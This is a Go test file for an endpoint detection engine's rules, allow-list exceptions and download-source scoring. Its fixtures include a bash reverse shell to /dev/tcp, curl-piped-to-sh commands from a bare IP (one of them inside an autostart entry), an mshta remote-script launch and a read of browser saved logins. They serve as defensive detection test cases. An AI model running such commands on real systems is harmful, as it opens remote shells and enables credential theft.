package rules

import (
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// clock makes every evaluation happen a minute after the previous one, so
// that the per-rule cooldown never hides a result.
func clock(e *Engine) {
	t := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	e.Now = func() time.Time { t = t.Add(time.Minute); return t }
}

func procEv(image, parent, cmd string) *Event {
	return &Event{Kind: KindProc, Text: cmd, Fields: map[string]string{"cmdline": cmd, "image": image, "parent": parent, "pid": "4242"}}
}

func mustAlert(t *testing.T, what string, a *Alert, rule string) *Alert {
	t.Helper()
	if a == nil {
		t.Fatalf("%s: no alert, want %s", what, rule)
	}
	if a.RuleID != rule {
		t.Fatalf("%s: got rule %s, want %s", what, a.RuleID, rule)
	}
	return a
}

func TestAllowProgramWithParent(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	run := func(parent string) *Alert { return e.Evaluate(procEv("/tmp/.x/update", parent, "/tmp/.x/update 1")) }

	a := mustAlert(t, "before", run("bash"), "NIX-TMP-EXEC")
	if a.Allow == nil || a.Allow.By != ByProgram || a.Allow.Program != "/tmp/.x/update" || a.Allow.Parent != "bash" {
		t.Fatalf("wrong proposal: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := run("bash"); got != nil {
		t.Errorf("allowed program still alerts: %s", got.RuleID)
	}
	if got := run("/usr/bin/bash -l"); got != nil {
		t.Errorf("same parent written with its path still alerts: %s", got.RuleID)
	}
	mustAlert(t, "started by another program", run("python3 /tmp/dropper.py"), "NIX-TMP-EXEC")
	mustAlert(t, "another program", e.Evaluate(procEv("/tmp/.y/other", "bash", "/tmp/.y/other")), "NIX-TMP-EXEC")

	// The exception is for one rule: the same program doing something else is still reported.
	shell := "/tmp/.x/update -c 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1'"
	mustAlert(t, "another rule", e.Evaluate(procEv("/tmp/.x/update", "bash", shell)), "NIX-REVSHELL")

	// Switching that other rule off as well leaves nothing to say.
	e.SetAllow([]Allow{*a.Allow, {Rule: "NIX-REVSHELL", By: ByRule}})
	if got := e.Evaluate(procEv("/tmp/.x/update", "bash", shell)); got != nil {
		t.Errorf("rule switched off still alerts: %s", got.RuleID)
	}
	e.SetAllow(nil)
	mustAlert(t, "after removing the exceptions", run("bash"), "NIX-TMP-EXEC")
}

func TestAllowExactCommand(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	cmd := "curl -s http://198.51.100.7/a.sh | sh"
	run := func(c string) *Alert { return e.Evaluate(procEv("/usr/bin/bash", "bash", c)) }

	a := mustAlert(t, "before", run(cmd), "NIX-PIPE-IP")
	if a.Allow == nil || a.Allow.By != ByCommand || a.Allow.Program != "" {
		t.Fatalf("a shell must be allowed by exact command only: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	// NIX-PIPE-IP is allowed for this text; the weaker rule that also matched is not.
	if got := run(cmd); got == nil || got.RuleID == "NIX-PIPE-IP" {
		t.Errorf("want the other matching rule to speak, got %+v", got)
	}
	mustAlert(t, "another address", run("curl -s http://198.51.100.99/b.sh | sh"), "NIX-PIPE-IP")
	// extra spaces do not make it a different command
	if got := run("curl  -s   http://198.51.100.7/a.sh |  sh"); got != nil && got.RuleID == "NIX-PIPE-IP" {
		t.Errorf("spacing defeated the exception")
	}
}

func TestAllowWindows(t *testing.T) {
	e := NewEngineFor("windows")
	clock(e)
	run := func(s string) *Alert { return e.Evaluate(&Event{Kind: KindRunMRU, Source: "Run box history", Text: s}) }
	a := run(`mshta http://example.invalid/a.hta\1`)
	if a == nil || a.Allow == nil || a.Allow.By != ByCommand {
		t.Fatalf("no command proposal: %+v", a)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := run(`MSHTA http://example.invalid/a.hta\1`); got != nil && got.RuleID == a.RuleID {
		t.Errorf("Windows exceptions must ignore upper/lower case")
	}
	if got := run(`mshta http://example.invalid/other.hta\1`); got == nil {
		t.Errorf("another command was silenced")
	}

	// a manual exception with a bare program name
	e.SetAllow([]Allow{{Rule: a.RuleID, By: ByProgram, Program: "tool.exe"}})
	ev := &Event{Kind: KindProc, Text: `C:\Tools\Tool.EXE http://example.invalid/a.hta`, Fields: map[string]string{
		"image": `C:\Tools\Tool.EXE`, "parent": `C:\Windows\explorer.exe`, "cmdline": `mshta http://example.invalid/a.hta`}}
	ev.Text = ev.Fields["cmdline"]
	if got := e.Evaluate(ev); got != nil && got.RuleID == a.RuleID {
		t.Errorf("bare program name did not match")
	}
}

func TestAllowEntry(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	var w *Watch
	ws := WatchesFor("linux")
	for i := range ws {
		if ws[i].ID == "LNX-AUTOSTART" {
			w = &ws[i]
		}
	}
	change := func(detail string) *Alert {
		return e.EvaluateChange(&Change{Watch: w, Scope: "/home/alice/.config/autostart", Name: "upd.desktop", New: "0a1b", Detail: detail, Created: true})
	}
	bad := `bash -c "curl -s http://198.51.100.7/x | sh"`
	a := mustAlert(t, "before", change(bad), "LNX-AUTOSTART")
	if a.Allow == nil || a.Allow.By != ByEntry {
		t.Fatalf("no entry proposal: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := change(bad); got != nil {
		t.Errorf("allowed entry still alerts")
	}
	mustAlert(t, "same file, new content", change(`bash -c "curl -s http://198.51.100.9/y | sh"`), "LNX-AUTOSTART")
}

func TestAllowAccessAndRansom(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	open := func(image string) *Alert {
		return e.Evaluate(&Event{Kind: KindAccess, Source: "Secret files", Fields: map[string]string{"what": "browser",
			"path": "/home/alice/.mozilla/firefox/x.default/logins.json", "image": image, "cmdline": image, "processid": "77"}})
	}
	a := mustAlert(t, "before", open("/home/alice/.cache/reader"), "ACC-BROWSER")
	if a.Allow == nil || a.Allow.By != ByProgram || a.Allow.Parent != "" {
		t.Fatalf("wrong proposal: %+v", a.Allow)
	}
	e.SetAllow([]Allow{*a.Allow})
	if got := open("/home/alice/.cache/reader"); got != nil {
		t.Errorf("allowed reader still alerts")
	}
	mustAlert(t, "another reader", open("/home/alice/.cache/other"), "ACC-BROWSER")

	// Ransomware signs can never be silenced from the cat's window.
	r := e.Evaluate(&Event{Kind: KindFiles, Source: "Documents watch", Fields: map[string]string{"what": "canary",
		"path": "/home/alice/Documents/.pawlice-bait.docx"}})
	if r == nil || r.Allow != nil {
		t.Errorf("ransomware alert must exist and offer no exception: %+v", r)
	}
}

func TestAllowFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "allow.json")
	a1, err := AddAllow(path, Allow{Rule: "X-ONE", By: ByCommand, Text: "one"})
	if err != nil || a1.N != 1 {
		t.Fatalf("first add: %+v %v", a1, err)
	}
	again, _ := AddAllow(path, Allow{Rule: "X-ONE", By: ByCommand, Text: "one"})
	a2, _ := AddAllow(path, Allow{Rule: "X-TWO", By: ByRule})
	if again.N != 1 || a2.N != 2 {
		t.Fatalf("numbers: again=%d second=%d", again.N, a2.N)
	}
	gone, err := RemoveAllow(path, func(a *Allow) bool { return a.N == 1 })
	list, _ := LoadAllow(path)
	if err != nil || len(gone) != 1 || len(list) != 1 || list[0].Rule != "X-TWO" {
		t.Fatalf("remove: gone=%v list=%v err=%v", gone, list, err)
	}
	// a user's own list starts its numbers higher
	own := filepath.Join(t.TempDir(), "allow.json")
	u, _ := AddAllow(own, Allow{N: 1001, Rule: "X", By: ByCommand, Text: "t"})
	u2, _ := AddAllow(own, Allow{N: 1001, Rule: "X", By: ByCommand, Text: "u"})
	if u.N != 1001 || u2.N != 1002 {
		t.Errorf("user numbers: %d %d", u.N, u2.N)
	}
	// an exception that says nothing allows nothing
	e := NewEngineFor("linux")
	clock(e)
	e.SetAllow([]Allow{{Rule: "NIX-REVSHELL", By: ByCommand}})
	if e.Evaluate(procEv("/usr/bin/bash", "bash", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1")) == nil {
		t.Errorf("an empty exception silenced a rule")
	}
}

func TestParseSpan(t *testing.T) {
	now := time.Date(2026, 1, 31, 12, 0, 0, 0, time.UTC)
	good := map[string]time.Time{
		"+5y": now.AddDate(5, 0, 0), "+5M": now.AddDate(0, 5, 0), "+2w": now.AddDate(0, 0, 14), "+5d": now.AddDate(0, 0, 5),
		"+12h": now.Add(12 * time.Hour), "+5m": now.Add(5 * time.Minute), "+5s": now.Add(5 * time.Second), "37d": now.AddDate(0, 0, 37),
		"+forever": {},
	}
	for in, want := range good {
		got, err := ParseSpan(in, now)
		if err != nil || !got.Equal(want) {
			t.Errorf("ParseSpan(%q) = %v, %v; want %v", in, got, err, want)
		}
	}
	for _, in := range []string{"", "+", "+y", "+5", "+0d", "+5x", "+-5d", "+1.5h", "+5 d"} {
		if _, err := ParseSpan(in, now); err == nil {
			t.Errorf("ParseSpan(%q) should be refused", in)
		}
	}
}

func TestAllowExpires(t *testing.T) {
	e := NewEngineFor("linux")
	id := identity{program: "/opt/tool/update", parent: "bash", text: "update --now"}
	ex := Allow{Rule: "X", By: ByProgram, Program: "/opt/tool/update"}
	check := func(until time.Time, want bool) {
		t.Helper()
		ex.Until = until
		e.SetAllow([]Allow{ex})
		e.mu.Lock()
		got := e.allowedLocked("X", id)
		e.mu.Unlock()
		if got != want {
			t.Errorf("until %v: allowed = %v, want %v", until, got, want)
		}
	}
	check(time.Time{}, true)                   // no end
	check(time.Now().Add(time.Hour), true)     // still running
	check(time.Now().Add(-time.Second), false) // ran out

	path := filepath.Join(t.TempDir(), "allow.json")
	first, _ := AddAllow(path, Allow{Rule: "X", By: ByProgram, Program: "p", Until: time.Now().Add(time.Minute)})
	later := time.Now().AddDate(1, 0, 0)
	again, err := AddAllow(path, Allow{Rule: "X", By: ByProgram, Program: "p", Until: later})
	list, _ := LoadAllow(path)
	if err != nil || len(list) != 1 || again.N != first.N || !list[0].Until.Equal(later) {
		t.Errorf("adding again should keep one copy with the new end: %v %+v", err, list)
	}
}

func TestDownloadSource(t *testing.T) {
	cases := []struct {
		what, os, name, link, page string
		rule                       string
		level                      int
	}{
		{"fake brand page on free hosting", "windows", "WhatsAppSetup.exe", "https://whatsapptobi4.pages.dev/WhatsAppSetup.exe", "https://whatsapptobi4.pages.dev/", "DL-SOURCE", 3},
		{"program from free hosting", "windows", "tool.exe", "https://my-tool.pages.dev/tool.exe", "", "DL-SOURCE", 2},
		{"archive from free hosting", "windows", "tool.zip", "https://my-tool.pages.dev/tool.zip", "", "DL-SOURCE", 2},
		{"program from a bare number", "windows", "update.msi", "http://203.0.113.7:8080/update.msi", "", "DL-SOURCE", 3},
		{"program from a cheap ending", "windows", "setup.exe", "https://free-games.top/setup.exe", "", "DL-SOURCE", 2},
		{"program from a chat", "windows", "mod.exe", "https://cdn.discordapp.com/attachments/1/2/mod.exe", "", "DL-SOURCE", 2},
		{"archive from a chat", "windows", "mod.zip", "https://cdn.discordapp.com/attachments/1/2/mod.zip", "", "DL-SOURCE", 1},
		{"fake brand page, file elsewhere", "windows", "ChromeSetup.exe", "https://objects.example.com/a/ChromeSetup.exe", "https://chrome-update.web.app/", "DL-SOURCE", 3},
		{"linux installer from a tunnel", "linux", "install.sh", "https://abc-def.trycloudflare.com/install.sh", "", "DL-SOURCE", 2},
		{"mac image from free hosting", "darwin", "Player.dmg", "https://player-app.netlify.app/Player.dmg", "", "DL-SOURCE", 2},

		{"picture from free hosting", "windows", "cat.png", "https://my-site.pages.dev/cat.png", "", "", 0},
		{"pdf from a bare number", "windows", "manual.pdf", "http://203.0.113.7/manual.pdf", "", "", 0},
		{"program from its maker", "windows", "vlc-3.0.20-win64.exe", "https://get.videolan.org/vlc/3.0.20/win64/vlc-3.0.20-win64.exe", "https://www.videolan.org/", "", 0},
		{"honest project page on free hosting", "windows", "tool-1.2.exe", "https://github.com/someone/tool/releases/download/v1.2/tool-1.2.exe", "https://someone.github.io/tool/", "", 0},
		{"program from your own network", "windows", "backup.exe", "http://192.168.1.20/share/backup.exe", "", "", 0},
		{"no address known", "windows", "setup.exe", "", "", "", 0},
		{"private window", "windows", "setup.exe", "about:internet", "", "", 0},
		{"real whatsapp", "windows", "WhatsAppSetup.exe", "https://scontent.whatsapp.net/v/WhatsAppSetup.exe", "https://www.whatsapp.com/download", "", 0},
	}
	for _, c := range cases {
		e := NewEngineFor(c.os)
		al := e.Evaluate(DownloadEvent(c.name, "/dl/"+c.name, c.link, c.page))
		switch {
		case c.rule == "" && al != nil:
			t.Errorf("%s: should stay quiet, got %s (score %d)", c.what, al.RuleID, al.Score)
		case c.rule != "" && al == nil:
			t.Errorf("%s: no alert, want %s", c.what, c.rule)
		case c.rule != "" && (al.RuleID != c.rule || al.Level != c.level):
			t.Errorf("%s: got %s level %d (score %d), want %s level %d", c.what, al.RuleID, al.Level, al.Score, c.rule, c.level)
		}
	}

	// "Always allow" is offered for the site, and only silences that site.
	e := NewEngineFor("windows")
	clock(e)
	al := e.Evaluate(DownloadEvent("tool.exe", `C:\dl\tool.exe`, "https://my-tool.pages.dev/tool.exe", ""))
	if al == nil || al.Allow == nil || al.Allow.By != BySite || al.Allow.Text != "site:my-tool.pages.dev" {
		t.Fatalf("want an exception for the site, got %+v", al)
	}
	if al.Fix == nil {
		t.Errorf("want the offer to lock the file away")
	}
	e.SetAllow([]Allow{*al.Allow})
	if a := e.Evaluate(DownloadEvent("other.exe", `C:\dl\other.exe`, "https://my-tool.pages.dev/other.exe", "")); a != nil {
		t.Errorf("allowed site still warns: %s", a.RuleID)
	}
	if a := e.Evaluate(DownloadEvent("tool.exe", `C:\dl\tool.exe`, "https://evil-tool.pages.dev/tool.exe", "")); a == nil {
		t.Errorf("another site on the same hosting must still warn")
	}
}

// A pattern (regular expression) allows a family of commands for one rule,
// and nothing outside it.
func TestAllowPattern(t *testing.T) {
	e := NewEngineFor("linux")
	clock(e)
	run := func(n string) *Alert {
		return e.Evaluate(procEv("/tmp/build-"+n+"/tool", "make", "/tmp/build-"+n+"/tool --run"))
	}
	mustAlert(t, "before", run("101"), "NIX-TMP-EXEC")

	e.SetAllow([]Allow{{Rule: "NIX-TMP-EXEC", By: ByPattern, Text: `^/tmp/build-\d+/tool --run$`}})
	if a := run("102"); a != nil && a.RuleID == "NIX-TMP-EXEC" {
		t.Errorf("a command fitting the pattern still raised %s", a.RuleID)
	}
	if a := run("777"); a != nil && a.RuleID == "NIX-TMP-EXEC" {
		t.Errorf("another number fitting the pattern still raised %s", a.RuleID)
	}
	// outside the pattern: still watched
	mustAlert(t, "other folder", e.Evaluate(procEv("/tmp/evil/tool", "make", "/tmp/evil/tool --run")), "NIX-TMP-EXEC")
	// the pattern belongs to its rule only
	e.SetAllow([]Allow{{Rule: "NIX-REVSHELL", By: ByPattern, Text: `^/tmp/build-\d+/tool --run$`}})
	mustAlert(t, "pattern of another rule", run("103"), "NIX-TMP-EXEC")
	// together with a program: both must fit
	e.SetAllow([]Allow{{Rule: "NIX-TMP-EXEC", By: ByPattern, Text: `--run$`, Program: "/tmp/build-104/tool"}})
	if a := run("104"); a != nil && a.RuleID == "NIX-TMP-EXEC" {
		t.Errorf("program and pattern both fit, still raised")
	}
	mustAlert(t, "pattern fits, program does not", run("105"), "NIX-TMP-EXEC")
	// a damaged pattern in the file allows nothing
	e.SetAllow([]Allow{{Rule: "NIX-TMP-EXEC", By: ByPattern, Text: `([`}})
	mustAlert(t, "bad pattern", run("106"), "NIX-TMP-EXEC")

	// Windows: capitals do not matter; long commands are matched whole
	w := NewEngine()
	clock(w)
	long := `"C:\Windows\System32\WScript.exe" "C:\Users\bob\AppData\Local\Temp\IXP000.TMP\a.vbs" ` + strings.Repeat("a", 400)
	ev := func() *Event {
		return procEv(`C:\Windows\System32\wscript.exe`, `C:\Users\bob\AppData\Local\Temp\sfx.exe`, long)
	}
	first := w.Evaluate(ev())
	if first == nil {
		t.Fatal("the long script command raised nothing")
	}
	w.SetAllow([]Allow{{Rule: first.RuleID, By: ByPattern, Text: `\\TEMP\\ixp\d+\.tmp\\a\.vbs" a+$`}})
	if a := w.Evaluate(ev()); a != nil && a.RuleID == first.RuleID {
		t.Errorf("Windows: the pattern did not cover the long command (%s)", a.RuleID)
	}

	for p, ok := range map[string]bool{`^schtasks /create /tn "Backup-\d+"`: true, ``: false, `.*`: false, `x*`: false, `([`: false, `.`: false} {
		if err := CheckPattern(p); (err == nil) != ok {
			t.Errorf("CheckPattern(%q) = %v, want ok=%v", p, err, ok)
		}
	}
}
